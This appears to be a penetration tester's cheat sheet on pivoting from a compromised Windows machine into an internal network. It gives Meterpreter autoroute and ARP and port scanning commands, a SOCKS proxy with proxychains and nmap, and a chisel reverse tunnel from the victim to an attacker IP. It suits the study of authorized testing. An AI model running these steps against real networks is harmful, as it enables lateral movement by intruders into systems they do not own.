# **Recon**

...

# **Internal Network** 
## Enumeration
### Linux

### Windows
How many NICs? Connection to different network?

`ipconfig`

More than one NIC?
What is the subnet of the other network?

Enumerate network:
Pivot - Set up proxy on currently exploited machine

**Meterpreter Session**

Set up routing rule:

background session and set up autoroute

`post/multi/manage/autoroute`

Confirm routing rule:

`meterpreter > run auotroute -p`

or

background meterpreter session

`route`

**Find active hosts on subnet**

`meterpreter > run post/windows/gather/arp_scanner RHOSTS=<subnet>/24`

Port Scan (with meterpreter):

`set auxiliary/scanner/portscan/tcp`

`set RHOSTS <IP/Range>`

`set RPORT <range>`



**Port Scan (with meterpreter + proxychains + NMAP)**:

background meterpreter session

`use auxiliary/server/socks_proxy`

SRVHOST leave as 0.0.0.0

`set SRVPORT <port>`

Check it is running:

`netstat -antp | grep <port>`

Edit proxychains.conf file if needed:

`mousepad /etc/proxychains4.conf`

Scan subnet utilising proxychains and NMAP:

* Can only perform TCP scan, No ping

`sudo proxychains4 nmap -sT -Pn <IP/Range>`

**Port Scan (with chisel + proxychains + NMAP)**:

Chisel
* set up a tunnelled proxy or port forward through a compromised system
* Needed on both attacking and target machine - OS dependant, linux + windows must be the same version
* https://github.com/jpillora/chisel/releases

Transfer correct Chisel binary to compromised machine

On Attack machine:

* server

`sudo ./chisel server -p <port> --socks5 --reverse`

On Compromised machine:
* client

`.\chisel.exe client <attacker IP>:<port above> R:socks`

A connection should be opened up and visible within the chisel output on attacker machine. Ensure /etc/proxychains4.conf is configured to use the correct port, as per output

NMAP via Proxychains:

* Can only perform TCP scan, No ping

`sudo proxychains4 nmap -sT -Pn <IP/Range>`